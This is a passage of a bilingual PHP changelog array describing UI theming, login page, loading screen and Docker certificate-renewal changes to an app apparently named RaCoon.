and active link are correct on both pages, the filesearch icon renders in the Reports nav, no hardcoded palette hex remains in the HTML, and inline scripts pass node --check; the Docker smoke test matches; the test user and its audit traces were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Dropdown profil mengikuti tema, panel tema sejajar dengan profil',
            'en' => 'Profile dropdown follows the theme, theme panel aligned with the profile',
        ],
        'body' => [
            'id' => 'Dua cacat visual di kolom profil diperbaiki. Pertama, background dropdown profil dan bahasa di assets/app.css masih hardcoded #161a21 (hitam), dan theme-v5.css hanya meng-override-nya untuk tema dracula dan ares — di tema ezXSS.ui dropdown profil tampil kolom hitam yang belang melawan halaman indigo, dan di racoon kebetulan tidak terlihat karena sama dengan --card. Background kedua dropdown kini var(--card), background pemicu profil/bahasa var(--card-2), dan warna border saat expanded/hover var(--muted); override per-tema dracula/ares tetap berlaku karena theme-v5.css dimuat setelah app.css. Kedua, panel tema diposisikan top: 0 relatif terhadap .profile-menu sehingga ujung atasnya menempel ke baris trigger avatar, sementara dropdown profil mulai di calc(100% + 8px) — hasilnya panel melayang lebih tinggi dan tidak sejajar. Kini panel memakai top yang sama dengan dropdown sehingga kedua layer rapat sejajar di kiri-kanan. Ketiga, saat header membungkus (wrap) di lebar sempit, grup kontrol kanan (.topbar__right) kini diberi margin-left: auto agar tetap rata kanan di barisnya sendiri, bukan melayang ke kiri. Versi app.css dibump ke v6 dan style.css ke v24. Uji: CSS tersaji diverifikasi memuat ketiga nilai baru; halaman alerts.php dengan cookie tema ezXSS.ui (kasus pada laporan) ter-render 200 dengan data-theme ezXSS.ui dan link CSS v6/v24; smoke test Docker memuat nilai yang sama; status 18 OK.',
            'en' => 'Two visual defects in the profile column were fixed. First, the profile and language dropdown backgrounds in assets/app.css were still hardcoded #161a21 (black), and theme-v5.css only overrode them for the dracula and ares themes — under ezXSS.ui the profile dropdown rendered as a black column clashing with the indigo page, and under racoon the bug was invisible only because the hex happens to equal --card. Both dropdown backgrounds now use var(--card), the profile/language trigger backgrounds var(--card-2), and the expanded/hover border color var(--muted); the per-theme dracula/ares overrides still apply because theme-v5.css loads after app.css. Second, the theme panel was positioned at top: 0 relative to .profile-menu, so its top edge stuck to the avatar trigger row while the profile dropdown starts at calc(100% + 8px) — the panel floated higher and misaligned. The panel now uses the same top as the dropdown so the two layers sit snugly side by side. Third, when the header wraps at narrow widths, the right control group (.topbar__right) now has margin-left: auto so it stays right-aligned on its own row instead of drifting left. app.css bumped to v6 and style.css to v24. Test: served CSS verified to carry all three new values; alerts.php with the ezXSS.ui theme cookie (the reported case) renders 200 with data-theme ezXSS.ui and the v6/v24 stylesheet links; the Docker smoke test serves the same values; status 18 OK.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Header satu baris di semua tema: grid bawaan ezXSS.ui dinetralkan',
            'en' => 'One-row header in every theme: built-in ezXSS.ui grid neutralized',
        ],
        'body' => [
            'id' => 'Akar masalah tata letak profil/bahasa/pencarian yang terdampar di baris kedua header: file tema assets/ezxss/app.css (dimuat paling akhir khusus tema ezXSS.ui) mendefinisikan .topbar__inner sebagai grid dua kolom (1fr auto) dengan max-width 1220px terpusat. Itu cocok untuk anatomi lama berisi dua bagian (brand + kontrol kanan), tetapi sejak nav dipindah ke header isinya menjadi tiga bagian (brand, nav, kontrol kanan) sehingga kontrol terlempar ke baris grid kedua dan melayang di tengah header, hanya pada tema ezXSS.ui. Perbaikan ditulis di blok adaptasi racoon dalam file yang sama: [data-theme="ezXSS.ui"] .topbar__inner dikembalikan ke display flex dengan max-width none, margin 0, padding-inline 0, min-height 0, gap 12px 16px; .topbar__right diberi margin-left auto. flex-wrap sengaja tidak dikunci di override itu (sempat dicoba, lalu dibatalkan setelah screenshot sempit menunjukkan nav terjepit di baris pertama) — penanganan satu baris untuk lebar >=1181px diatur di assets/style.css (@media min-width:1181px flex-wrap nowrap), sementara <=1180px tetap memakai desain lama (kontrol kanan atas, nav turun ke baris kedua); selector media sempit dinaikkan spesifisitasnya menjadi .topbar .topbar-nav agar justify-content flex-start tidak kalah dari tema ez. Versi ezxss/app.css dibump ke v5 (termasuk referensi di report.php dan public_share.php) dan style.css ke v26. Uji visual langsung memakai screenshot Chromium headless dari HTML hasil render asli (user sementara): empat kombinasi diverifikasi satu per satu — ezXSS.ui dan racoon pada lebar 1440px tampil satu baris (brand kiri, nav tengah, search/bahasa/profil pojok kanan), pada lebar 1000px keduanya tampil kontrol di kanan atas dan nav rata kiri di baris kedua; smoke test Docker memuat CSS baru dan status 18 OK; user uji, fixture, dan screenshot dibersihkan.',
            'en' => 'Root cause of the profile/language/search controls being stranded on the header second row: the theme file assets/ezxss/app.css (loaded last, only for the ezXSS.ui theme) defines .topbar__inner as a two-column grid (1fr auto) with a centered max-width of 1220px. That suited the old two-part anatomy (brand + right controls), but since the nav moved into the header there are three parts (brand, nav, right controls), so the controls were thrown onto the second grid row floating mid-header, only under ezXSS.ui. The fix lives in the racoon adaptation block of that same file: [data-theme="ezXSS.ui"] .topbar__inner returns to display flex with max-width none, margin 0, padding-inline 0, min-height 0, gap 12px 16px; .topbar__right gets margin-left auto. flex-wrap is deliberately not locked in that override (tried first, then reverted after a narrow screenshot showed the nav squeezed onto the first row) — the one-row behavior for widths >=1181px is handled in assets/style.css (@media min-width:1181px flex-wrap nowrap), while <=1180px keeps the existing design (controls top-right, nav drops to the second row); the narrow media selector specificity was raised to .topbar .topbar-nav so flex-start wins over the ez theme. ezxss/app.css bumped to v5 (including references in report.php and public_share.php) and style.css to v26. Test with real headless Chromium screenshots of genuinely rendered pages (temporary user): all four combinations verified — ezXSS.ui and racoon at 1440px render one row (brand left, nav center, search/language/profile top-right), at 1000px both render controls top-right and the nav left-aligned on the second row; the Docker smoke test serves the new CSS and status is 18 OK; the test user, fixtures, and screenshots were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Teks tab aktif putih dan nav header mengelompok ke kanan di semua tema',
            'en' => 'White active-tab text and right-grouped header nav in every theme',
        ],
        'body' => [
            'id' => 'Dua penyelarasan header terhadap referensi ezXSS 5.0. Pertama, teks tab aktif (Dashboard/kawan-kawan) sebelumnya hitam di tema racoon dan ezXSS.ui: di racoon --on-accent memang disetel gelap (#08131a) karena diaplikasikan untuk tombol cyan terang, sedangkan blok fallback ezXSS.ui di theme-v5.css sama sekali tidak mendefinisikan --on-accent sehingga ikut gelap di atas pill biru. Kini tab aktif header (link dan tombol grup) memakai color: var(--text) — nyaris putih di keempat tema — lewat satu rule khusus di assets/style.css, sementara tombol primer tetap memakai --on-accent agar teks di atas cyan tetap terbaca. Blok ezXSS.ui di theme-v5.css juga dilengkapi --on-accent: #ffffff yang hilang, sehingga permukaan aksen lain di tema itu ikut benar. Kedua, nav header di tema racoon/ares/dracula ter-center dengan celah kosong besar di kedua sisinya (justify-content: center), berjarak dan tidak konsisten dengan tema ezXSS.ui yang mengelompok ke kanan; .topnav kini justify-content: flex-end di assets/style.css sehingga brand di kiri dan nav+kontrol mengelompok rapi di kanan pada semua tema (perilaku sempit <=1180px tidak berubah: nav turun ke baris kedua rata kiri). Versi style.css dibump ke v27 dan theme-v5.css ke v7. Uji visual memakai screenshot Chromium headless dari halaman dashboard hasil render asli pada keempat tema: teks tab aktif putih di atas pill aksen masing-masing tema (cyan, biru, crimson, indigo), nav mengelompok ke kanan tanpa celah tengah, dan lebar sempit 1000px tetap kontrol kanan atas + nav baris kedua; smoke test Docker memuat CSS baru dan status 18 OK; user uji dan fixture dibersihkan.',
            'en' => 'Two header alignments against the ezXSS 5.0 reference. First, the active tab text (Dashboard and friends) was black under racoon and ezXSS.ui: racoon sets --on-accent dark (#08131a) because it is meant for bright cyan buttons, while the ezXSS.ui fallback block in theme-v5.css did not define --on-accent at all, so it also fell back to dark on the blue pill. The active header tab (links and group buttons) now uses color: var(--text) — near-white in all four themes — via one dedicated rule in assets/style.css, while primary buttons keep --on-accent so text on cyan stays readable. The ezXSS.ui block in theme-v5.css also gained the missing --on-accent: #ffffff, fixing other accent surfaces under that theme. Second, the header nav under racoon/ares/dracula was centered with large empty gaps on both sides (justify-content: center), spaced out and inconsistent with ezXSS.ui where it groups to the right; .topnav is now justify-content: flex-end in assets/style.css so the brand sits left and nav+controls group neatly on the right in every theme (narrow <=1180px behavior unchanged: nav drops to a left-aligned second row). style.css bumped to v27 and theme-v5.css to v7. Visual test with headless Chromium screenshots of the genuinely rendered dashboard under all four themes: white active-tab text on each theme accent pill (cyan, blue, crimson, indigo), nav grouped right with no center gap, and the 1000px narrow width still shows controls top-right plus the nav on the second row; the Docker smoke test serves the new CSS and status is 18 OK; the test user and fixtures were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Halaman login bersih: tanpa header, label, dan tombol tampilkan sandi',
            'en' => 'Clean login page: no header, no field labels, no show-password toggle',
        ],
        'body' => [
            'id' => 'Halaman login (/racoon) disederhanakan atas permintaan agar tegas, bersih, dan rapi. Header compact dihilangkan seluruhnya dari cabang compact layout_header (satu-satunya pemanggil compact adalah login): ikon brand di kiri, select tema, dan tombol bahasa di kanan tidak lagi dirender, sehingga halaman langsung membuka kartu login yang terpusat penuh (min-height .login-wrap kini 100vh tanpa mengurangi tinggi header yang sudah tidak ada). Label di atas kedua kolom ("Nama pengguna" dan "Sandi") dihapus; input tetap terjangkau teknologi bantu lewat aria-label berisi teks yang sama. Placeholder kolom nama pengguna diganti menjadi "Nama Kamu" (EN: "Your name") dan placeholder sandi menjadi teks kunci login.password ("Sandi"/"Password", menggantikan deretan bullet), keduanya ditebalkan lewat rule ::placeholder khusus #login-username/#login-password. Tombol Tampilkan/Sembunyikan pada kolom sandi dibuang beserta handlernya di assets/login.js (referensi elemen null akan mematahkan listener submit bila dibiarkan), entri show/hide pada LOGIN_STRINGS, dan CSS .password-wrap/.pw-toggle yang tidak lagi dipakai. Logo racoon di dalam kartu diperkecil sedikit: batas tinggi gambar login dan min-height wadahnya diturunkan dari 150px ke 120px di empat rule login pada assets/style.css. style.css dibump ke v28. Konsekuensi yang disengaja: tema dan bahasa sebelum login kini mengikuti cookie/default (racoon + Indonesia); keduanya tetap bisa diganti setelah masuk lewat dropdown profil. Uji: login POST user sementara tetap 302 ke /dashboard tanpa tombol toggle; halaman tamu memuat 0 header compact dan 0 toggle dengan placeholder baru; screenshot Chromium headless pada tema racoon dan ezXSS.ui menunjukkan kartu terpusat tanpa header dan label, placeholder tebal, logo lebih kecil; assets/login.js lolos node --check; smoke test Docker sama; status 18 OK; user uji dan fixture dibersihkan.',
            'en' => 'The login page (/racoon) was simplified on request to be firm, clean, and neat. The compact header was removed entirely from the compact branch of layout_header (login is its only caller): the brand icon on the left, the theme select, and the language button on the right are no longer rendered, so the page opens straight onto the login card, fully centered (.login-wrap min-height is now 100vh without subtracting a header that no longer exists). The labels above both fields ("Nama pengguna" and "Sandi") were removed; the inputs stay assistive-technology friendly via aria-label carrying the same text. The username placeholder became "Nama Kamu" (EN: "Your name") and the password placeholder now uses the login.password string ("Sandi"/"Password", replacing the bullet run), both bold via a dedicated ::placeholder rule for #login-username/#login-password. The show/hide password button was dropped along with its handler in assets/login.js (leaving the null element reference would break the submit listener registration), the show/hide entries in LOGIN_STRINGS, and the now-unused .password-wrap/.pw-toggle CSS. The racoon logo inside the card shrank slightly: the login image max-height and its containers min-height dropped from 150px to 120px in the four login rules in assets/style.css. style.css bumped to v28. Deliberate consequence: theme and language before login now follow the cookie/default (racoon + Indonesian); both remain changeable after signing in via the profile dropdown. Test: a temporary-user login POST still redirects 302 to /dashboard with no toggle button present; the guest page contains 0 compact headers and 0 toggles with the new placeholders; headless Chromium screenshots under racoon and ezXSS.ui show a centered card with no header or labels, bold placeholders, and a smaller logo; assets/login.js passes node --check; the Docker smoke test matches; status 18 OK; the test user and fixtures were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Autofill mengikuti tema dan tab aktif berborder aksen bercahaya',
            'en' => 'Autofill follows the theme and the active tab gets a glowing accent border',
        ],
        'body' => [
            'id' => 'Dua perbaikan visual. Pertama, kolom username di halaman login tampil putih dengan teks hitam saat kredensial terisi otomatis oleh browser: stylesheet internal Chrome mengecat ulang bidang autofill dan tidak ada rule yang melawannya. Kini assets/style.css punya rule input:-webkit-autofill (termasuk varian hover/focus) yang mengecat ulang bidang dengan inset shadow 1000px berwarna --card-2 milik tema aktif, teks --text (lewat -webkit-text-fill-color agar tidak tertimpa cat internal Chrome), caret dan border selaras, ditambah transisi panjang agar tidak berkedip; Firefox dicakup rule input:-moz-autofill terpisah. :root juga mendapat color-scheme: dark karena keempat tema memang gelap. Rule ini global sehingga semua kolom isian (termasuk pencarian) ikut konsisten, dan di tema ezXSS.ui nilai --card-2 dari blok fallback membuatnya sama dengan permukaan input tema itu. Kedua, tab header yang dipilih di tema racoon, dracula, dan ares kurang kontras — terburuk di dracula yang rule temanya memberi pill aktif berlatar #101319 nyaris hitam di atas header nyaris hitam. Rule tab aktif di style.css kini lengkap: latar --accent, label nyaris putih var(--text), border --accent-2 milik masing-masing tema, dan glow luar color-mix(var(--accent) 45%) sehingga tab terpilih terlihat tersorot jelas di keempat tema tanpa mengubah pill ezXSS.ui yang sudah baik selain menambah border dan glow yang sama. style.css dibump ke v29. Uji: screenshot Chromium headless halaman dashboard hasil render asli pada tema racoon, dracula, dan ares menunjukkan pill aktif dengan border aksen tema + glow dan teks putih (dracula kini pill indigo terang, bukan lagi gelap tak terlihat); rule autofill terverifikasi ada di CSS tersaji dan di image Docker; status 18 OK; user uji dan fixture dibersihkan. Catatan: autofill asli tidak bisa direproduksi di browser headless tanpa profil tersimpan, jadi bagian autofill diverifikasi dari CSS tersaji dan teknik standarnya, sedangkan sorotan tab diverifikasi visual langsung.',
            'en' => 'Two visual fixes. First, the username field on the login page turned white with black text whenever the browser autofilled saved credentials: Chrome internal stylesheet repaints autofilled fields and nothing overrode it. assets/style.css now has an input:-webkit-autofill rule (including hover/focus variants) that repaints the field with a 1000px inset shadow in the active theme --card-2, --text text (via -webkit-text-fill-color so the internal Chrome paint cannot win), matching caret and border, plus a long transition to stop flashing; Firefox is covered by a separate input:-moz-autofill rule. :root also gained color-scheme: dark since all four themes are dark. The rule is global, so every input (search boxes included) stays consistent, and under ezXSS.ui the fallback block --card-2 equals that theme input surface. Second, the selected header tab under racoon, dracula, and ares lacked contrast — worst under dracula, whose theme rule gave the active pill a near-black #101319 background on a near-black header. The active-tab rule in style.css is now complete: --accent background, near-white var(--text) label, a --accent-2 border in each theme own color, and an outer color-mix(var(--accent) 45%) glow, so the selected tab is clearly highlighted in all four themes (ezXSS.ui only gains the same border/glow). style.css bumped to v29. Test: headless Chromium screenshots of the genuinely rendered dashboard under racoon, dracula, and ares show the active pill with themed accent border + glow and white text (dracula is now a bright indigo pill, no longer invisible dark); the autofill rules are verified present in the served CSS and in the Docker image; status 18 OK; the test user and fixtures were cleaned up. Note: real autofill cannot be reproduced in a headless browser without a saved profile, so the autofill part is verified from the served CSS and its standard technique, while the tab highlight is verified visually.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Border box tema aktif RaCoon dibuat terang menyala',
            'en' => 'RaCoon active theme box gets a bright glowing border',
        ],
        'body' => [
            'id' => 'Di panel pemilih tema, border kotak tema aktif memakai var(--accent) di semua tema. Pada tema Ares, Dracula, dan ezXSS.ui border aksen itu terbaca terang, tetapi pada RaCoon cyan #58c4dd di atas latar kotak yang gelap terbaca redup sehingga kotak aktifnya terlihat tanpa border terang seperti tema lain. Khusus tema racoon kini ditambah override html[data-theme="racoon"] .theme-box.active: border memakai color-mix(in srgb, var(--accent) 35%, var(--text)) sehingga menjadi tint terang nyaris putih, ditambah glow luar 0 0 12px color-mix(accent 45%) dan transisi box-shadow. Tema lain tidak diubah karena border aksennya sudah disetujui tampil baik. style.css dibump ke v30. Uji visual langsung memakai screenshot Chromium headless dari halaman dashboard hasil render asli dengan panel tema dipaksa terbuka: kotak RaCoon aktif kini berborder terang bercahaya setara kecerahan Ares/Dracula/ezXSS.ui disertai tanda centang; smoke test Docker memuat rule baru dan status 18 OK; user uji dan fixture dibersihkan.',
            'en' => 'In the theme picker panel, the active theme box border uses var(--accent) in every theme. Under Ares, Dracula, and ezXSS.ui that accent border reads bright, but under RaCoon the #58c4dd cyan on the dark box reads dim, so its active box looked like it had no bright border like the other themes. RaCoon now has a dedicated override, html[data-theme="racoon"] .theme-box.active: the border uses color-mix(in srgb, var(--accent) 35%, var(--text)) for a light near-white tint, plus an outer 0 0 12px color-mix(accent 45%) glow and a box-shadow transition. The other themes are untouched because their accent borders already looked right. style.css bumped to v30. Visual test with headless Chromium screenshots of the genuinely rendered dashboard with the theme panel forced open: the active RaCoon box now shows a bright glowing border on par with Ares/Dracula/ezXSS.ui plus the check mark; the Docker smoke test serves the new rule and status is 18 OK; the test user and fixtures were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Pesan key WhatsApp skyX menunjuk path settings yang benar',
            'en' => 'skyX WhatsApp key message points at the correct settings path',
        ],
        'body' => [
            'id' => 'Banner dan catatan "RapidAPI key is not configured" pada halaman skyX menulis path skyx/settings.json, padahal skyx_settings() di skyx.php membaca racoon-data/skyx/settings.json — pengguna yang mengikuti teks lama akan membuat file di tempat yang salah dan key tetap tidak terbaca. Teks kunci i18n skyx.whatsapp_missing_key (ID dan EN) kini menulis racoon-data/skyx/settings.json. Perlu dicatat kegagalan pada laporan awalnya bukan bug kode: modul WhatsApp OSINT memang menolak berjalan tanpa key RapidAPI (host whatsapp-osint.p.rapidapi.com) di field whatsapp_osint_key maupun env WHATSAPP_OSINT_KEY/RAPIDAPI_KEY; file settings.json yang ada saat itu hanya berisi enabled, nettacker_bin, opencode_bin, dan updated. Modul lain tidak terpengaruh. Uji: php -l bersih dan tidak ada lagi teks path lama di i18n; paritas kunci tidak berubah.',
            'en' => 'The "RapidAPI key is not configured" banner and note on the skyX page pointed at skyx/settings.json, while skyx_settings() in skyx.php actually reads racoon-data/skyx/settings.json — anyone following the old text would create the file in the wrong place and the key would still not be picked up. The i18n key skyx.whatsapp_missing_key (ID and EN) now says racoon-data/skyx/settings.json. Note the originally reported failure itself was not a code bug: the WhatsApp OSINT module deliberately refuses to run without a RapidAPI key (host whatsapp-osint.p.rapidapi.com) in the whatsapp_osint_key field or the WHATSAPP_OSINT_KEY/RAPIDAPI_KEY env vars; the settings.json present at the time only contained enabled, nettacker_bin, opencode_bin, and updated. Other modules were unaffected. Test: php -l clean and no old path text remains in i18n; key parity unchanged.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Permukaan flows dan skyX mengikuti tema, tidak lagi hitam hardcoded',
            'en' => 'Flows and skyX surfaces follow the theme, no longer hardcoded black',
        ],
        'body' => [
            'id' => 'Dua halaman masih membawa palet gelap hardcoded sendiri sehingga di tema ezXSS.ui muncul kolom hitam yang belang. Pertama, assets/proxy-flow.css mendefinisikan variabel --flows-* dari palet dracula dan puluhan warna pemakaian masih hex langsung (#101319, #1b1f2a, #0f131b untuk hover baris, #11151c, badge method, dan lain-lain); theme-v5.css hanya memetakan variabel itu untuk racoon dan ares, sehingga di ezXSS.ui seluruh halaman flows terjebak palet hitam lama. Kini semua warna pemakaian di body proxy-flow.css diganti variabel --flows-* (terverifikasi skrip dengan hitungan per penggantian; sisa hex di body nol, definisi variabel bawaan dracula tetap), dan theme-v5.css mendapat blok html[data-theme="ezXSS.ui"] .flows-shell yang memetakan seluruh variabel --flows-* ke variabel tema ez (panel ke --card/--card-2, teks ke --text/--muted, aksen ke --accent/--accent-2, hijau/merah/amber ke --ok/--err dalam bentuk color-mix). Kedua, blok <style> inline skyx.php meng-hardcode seluruh permukaan form dan panelnya (input/select #0b1220, notice #101b2d, error, pill status, badge severity, chip, fase recon, modal, banner, tombol master) sehingga di ezXSS.ui tampil kotak hitam di tengah halaman indigo; ketigapuluh sembilan rule permukaan itu kini memakai variabel tema (input ke --card-2, notice beraksen tint, status/severity memakai color-mix dari --ok/--err/--accent/amber ke atas --card), sedangkan area terminal dan output konsol sengaja tetap gelap karena memang permukaan konsol di semua tema. Versi proxy-flow.css dibump ke v5 dan theme-v5.css ke v8. Uji visual langsung memakai screenshot Chromium headless dari halaman flows dan skyX hasil render asli bertema ezXSS.ui: tidak ada lagi baris/kotak hitam — filter, tombol, baris tabel, kotak notice, select modul, pill master, dan tabel tugas mengikuti palet indigo tema; halaman flows tema racoon tidak berubah tampilannya; smoke test Docker memuat CSS baru (0 hex di body proxy-flow) dan status 18 OK; user uji dan fixture dibersihkan.',
            'en' => 'Two pages still carried their own hardcoded dark palettes, so under ezXSS.ui black boxes stood out. First, assets/proxy-flow.css defines --flows-* variables from the dracula palette and dozens of usages were still direct hex (#101319, #1b1f2a, #0f131b for row hover, #11151c, method badges, and more); theme-v5.css only mapped those variables for racoon and ares, so under ezXSS.ui the whole flows page was stuck on the old black palette. Every usage color in the proxy-flow.css body now goes through the --flows-* variables (verified by a counted script; zero hex remains in the body, the built-in dracula variable definitions stay), and theme-v5.css gained an html[data-theme="ezXSS.ui"] .flows-shell block mapping every --flows-* variable onto the ez theme variables (panels to --card/--card-2, text to --text/--muted, accents to --accent/--accent-2, green/red/amber to --ok/--err via color-mix). Second, the inline <style> block in skyx.php hardcoded its entire form and panel surface set (inputs/selects #0b1220, notice #101b2d, error, status pills, severity badges, chips, recon phases, modal, banner, master toggle), reading as black boxes mid-page under ezXSS.ui; those thirty-nine surface rules now use theme variables (inputs to --card-2, an accent-tinted notice, status/severity via color-mix of --ok/--err/--accent/amber over --card), while terminal and console output areas intentionally stay dark as console surfaces in every theme. proxy-flow.css bumped to v5 and theme-v5.css to v8. Visual test with headless Chromium screenshots of the genuinely rendered flows and skyX pages under ezXSS.ui: no more black rows or boxes — filters, buttons, table rows, notice box, module select, master pill, and the jobs table all follow the indigo theme palette; the racoon flows page is visually unchanged; the Docker smoke test serves the new CSS (0 hex left in the proxy-flow body) and status is 18 OK; the test user and fixtures were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Tombol Masuk ringkas dengan pemilih bahasa dan loading screen ikon berkedip',
            'en' => 'Compact login button with language picker and blinking-icon loading screen',
        ],
        'body' => [
            'id' => 'Tiga penyelarasan. Pertama, tombol Masuk pada form login yang semula membentang selebar kartu kini selebar teksnya: tombol dibungkus baris .login-actions bersama pemilih bahasa, .login-submit di dalamnya width auto dengan padding horizontal 22px. Kedua, di baris yang sama sekarang ada pemilih bahasa Indonesia/English (ikon globe + teks, bahasa aktif disorot aksen dan aria-current) menempel di kanan tombol — refleksi dari pemilih bahasa yang dihapus dari header compact sesi sebelumnya, memakai lang_url() yang sudah ada sehingga ?lang= dan cookie bekerja sama. Ketiga, semua halaman aplikasi kini punya loading screen: div #racoon-task-loader berisi ikon racoon kecil (72px) dengan animasi @keyframes rac-blink (opacity dan skala berkedip 1 detik) di atas latar var(--bg), dirender layout_header/layout_footer untuk semua halaman termasuk login. Script footer menyembunyikannya saat window load (minimum tampil 450ms, fade 350ms, lalu elemennya dihapus), menampilkannya lagi saat mengklik tautan internal atau submit form biasa (form AJAX yang preventDefault tidak memicu), dengan timeout keamanan 3,5–4 detik dan penanganan pageshow bfcache; noscript menyembunyikan loader agar tanpa JS halaman tetap bisa dipakai, dan prefers-reduced-motion mematikan animasi kedip. style.css dibump ke v31. Uji: login POST user sementara tetap 302; screenshot Chromium headless halaman login menunjukkan tombol Masuk ringkas dan Indonesia|English sejajar di baris yang sama; screenshot dashboard dengan script loader dinonaktifkan pada fixture menunjukkan ikon kecil berkedip di tengah layar, dan screenshot dashboard normal menunjukkan loader hilang otomatis setelah termuat; ke-13 script inline dari halaman login dan dashboard lolos node --check; smoke test Docker memuat markup loader dan pemilih bahasa; status 18 OK; user uji dan fixture dibersihkan.',
            'en' => 'Three alignments. First, the login submit button that used to stretch across the whole card now fits its text: it sits in a .login-actions row, with .login-submit set to auto width and 22px horizontal padding inside that row. Second, the same row now carries an Indonesia/English language picker (globe icon + text, active language highlighted with aria-current) pushed to the right of the button — restoring the picker removed from the compact header in the previous session, reusing the existing lang_url() so ?lang= and the cookie behave the same. Third, every app page now has a loading screen: the #racoon-task-loader div holds a small 72px racoon icon with a @keyframes rac-blink animation (opacity/scale blink, 1s) over a var(--bg) backdrop, rendered by layout_header/layout_footer on all pages including login. A footer script hides it on window load (450ms minimum display, 350ms fade, then the element is removed), shows it again when following an internal link or submitting a plain form (AJAX forms that preventDefault do not trigger it), with 3.5–4s safety timeouts and bfcache pageshow handling; a noscript rule hides the loader so the page stays usable without JS, and prefers-reduced-motion stops the blink. style.css bumped to v31. Test: a temporary-user login POST still redirects 302; a headless Chromium screenshot of the login page shows the compact Masuk button and Indonesia|English aligned on one row; a dashboard screenshot with the loader script disabled in the fixture shows the small blinking icon centered, and a normal dashboard screenshot shows the loader gone after load; all 13 inline scripts from the login and dashboard pages pass node --check; the Docker smoke test serves the loader markup and language picker; status 18 OK; the test user and fixtures were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'ui',
        'title' => [
            'id' => 'Background loading screen kini blur kaca',
            'en' => 'Loading screen backdrop is now frosted blur',
        ],
        'body' => [
            'id' => 'Background .task-loader yang semula solid var(--bg) kini color-mix(in srgb, var(--bg) 72%, transparent) dengan backdrop-filter blur(12px) (termasuk prefix -webkit- untuk Safari), sehingga isi halaman di baliknya terlihat buram seperti kaca es sementara ikon racoon berkedip tetap tajam di tengah. Fade-out yang sudah ada tetap bekerja karena opacity menganimasikan seluruh lapisan termasuk blur-nya. style.css dibump ke v32. Uji visual langsung memakai screenshot Chromium headless dari dashboard hasil render asli dengan script loader dinonaktifkan pada fixture: konten dashboard terlihat buram di balik layar loading dan ikon racoon kecil tajam di tengah; smoke test Docker memuat rule backdrop-filter baru dan status 18 OK; user uji dan fixture dibersihkan.',
            'en' => 'The .task-loader backdrop was a solid var(--bg); it is now color-mix(in srgb, var(--bg) 72%, transparent) with backdrop-filter blur(12px) (including the -webkit- prefix for Safari), so the page content behind it reads as frosted glass while the blinking racoon icon stays sharp in the center. The existing fade-out still works because opacity animates the whole layer including its blur. style.css bumped to v32. Visual test with a headless Chromium screenshot of the genuinely rendered dashboard with the loader script disabled in the fixture: dashboard content appears blurred behind the loading screen and the small racoon icon is sharp in the center; the Docker smoke test serves the new backdrop-filter rule and status is 18 OK; the test user and fixtures were cleaned up.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Instruksi Docker diverifikasi, langkah reload sertifikat ditambahkan',
            'en' => 'Docker instructions verified, certificate reload step added',
        ],
        'body' => [
            'id' => 'Instruksi pemasangan Docker (cp .env.example .env, isi domain dan certbotEmail, docker compose up -d --build, port loopback 8080/8443, varian VPS 80/443 tanpa prefix 127.0.0.1, perintah certbot renew, dan status image racoon5:docker-test) diperiksa ulang terhadap .env.example, docker-compose.yml, docker-entrypoint.sh, dan vhost ACME, lalu interpolasi compose divalidasi dengan docker compose config untuk nilai contoh dan varian VPS. Semua klaim cocok: nama variabel domain/certbotEmail/dockerHttpPort/dockerHttpsPort sama dengan interpolasi compose, port terbit sesuai, path webroot renew (/data/letsencrypt) sama dengan Alias ACME di vhost-80, konfigurasi renewal persisten di volume letsencrypt-certs, image uji 1,12GB masih ada lokal dan tidak ada kontainer/data uji yang tersisa. Satu celah ditutup: perintah renew asli tidak menyebut bahwa Apache harus dimuat ulang agar sertifikat baru dipakai (tanpanya Apache terus menyajikan sertifikat lama dari memori sampai restart); komentar di docker-compose.yml dan docker-entrypoint.sh kini menambahkan docker compose exec racoon apache2ctl graceful setelah renew. Perubahan hanya komentar, tanpa perubahan perilaku image.',
            'en' => 'The Docker install instructions (cp .env.example .env, fill domain and certbotEmail, docker compose up -d --build, loopback 8080/8443 defaults, the clean-VPS 80/443 variant without the 127.0.0.1 prefix, the certbot renew command, and the racoon5:docker-test image status) were re-checked against .env.example, docker-compose.yml, docker-entrypoint.sh, and the ACME vhost, then compose interpolation was validated with docker compose config for both the example values and the VPS variant. Every claim holds: the domain/certbotEmail/dockerHttpPort/dockerHttpsPort variable names match the compose interpolation, published ports resolve as documented, the renew webroot (/data/letsencrypt) matches the ACME alias in vhost-80, renewal config persists in the letsencrypt-certs volume, the 1.12GB test image still exists locally with no leftover test containers or data. One gap was closed: the original renew command never mentioned reloading Apache so the new certificate actually takes effect (without it Apache keeps serving the old cert from memory until restart); comments in docker-compose.yml and docker-entrypoint.sh now add docker compose exec racoon apache2ctl graceful after renew. Comment-only change, no image behavior change.',
        ],
    ],
    [
        'date' => '2026-12-15',
        'tag' => 'infra',
        'title' => [
            'id' => 'Memori pra-launch publik ditulis di docs/PRA-LAUNCH.md',
            'en' => 'Pre-launch memory written to docs/PRA-LAUNCH.md',
        ],
        'body' => [
